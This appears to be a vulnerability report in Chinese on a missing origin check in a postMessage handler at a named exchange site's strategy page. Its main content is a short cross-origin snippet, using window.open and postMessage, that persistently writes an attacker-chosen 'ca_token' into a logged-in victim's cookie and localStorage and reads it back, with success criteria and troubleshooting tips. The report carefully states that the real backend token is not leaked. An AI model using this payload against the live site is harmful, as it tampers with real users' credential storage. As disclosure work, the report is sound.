# zke.com /en_US/strategyca postMessage set_ca_token 无 origin 校验

## 前置
- 受害者在 www.zke.com 已登录（浏览器存在前端可读的 token cookie，页面 store.isLogin=true）
- 攻击者控制任意外源页面（http/https 均可）
- 站点 `X-Frame-Options: SAMEORIGIN`，因此用 window.open，不能用 iframe；无 CSP
- 真实浏览器需一次点击绕过弹窗拦截

## 页面侧代码（chunk 4305，route strategyca）
```js
window.addEventListener('message', handleMessage);

if ("set_ca_token" === t.data.type) {
  e.iframeCaToken = t.data.ca_token;
  TV("ca_token", ...);                                  // 写 cookie
  n._k.set("zkecaIframeCaToken",
    JSON.stringify({ caToken: t.data.ca_token, userId: e.userId }));
}
```
外层没有 `t.origin` 校验。

## 攻击页（跨源）
```js
const w = window.open('https://www.zke.com/en_US/strategyca');
w.postMessage({ type: 'set_ca_token', ca_token: 'zzq-canary-<rand>' }, '*');
```

结果：
- 受害页 `document.cookie` 出现 `ca_token=zzq-canary-<rand>`
- `localStorage.myStorage` 变为
  `{"zkecaIframeCaToken":"{\"caToken\":\"zzq-canary-<rand>\",\"userId\":<victimUserId>}"}`
- 刷新后仍在（持久化）

## 回读
```js
w.postMessage({ type: 'get_ca_token' }, '*');
```
→ 攻击页收到 `{"type":"return_ca_token","ca_token":"zzq-canary-<rand>"}`

## 修正边界（重要，避免夸大）
- 未 seed 的登录页连续 5 次 `get_ca_token` 回包数为 0（`JSON.parse(undefined)` 抛错）
- 真实后端 CA Token 存在 `myStorage.zkecaCaToken`，不在 `zkecaIframeCaToken`
- 因此 get_ca_token 本身并不直接泄露后端真实 CA Token；本条成立的是：可跨源持久注入并回读攻击者可控值，影响 CA iframe 协议拿到的凭据槽位

## 判据
1. 跨源 postMessage 后受害者 cookie/localStorage 出现攻击者标记
2. 刷新后标记仍存在（持久化）
3. get_ca_token 回包内容等于注入值
4. 阴性对照：未注入时不回包 / 匿名 get 返回空

## 失败时的常见原因
- 无回包：受害页未登录、窗口未加载完成、弹窗被浏览器拦截，或目标页未挂载该 chunk
- 写入后刷新丢失：localStorage 键名/域不对（应看 myStorage 而非顶层键）
- get_ca_token 无响应：未先 set，或页面版本已补 origin 校验（此时本条失效）
- 用 iframe：被 X-Frame-Options 拦，改用 window.open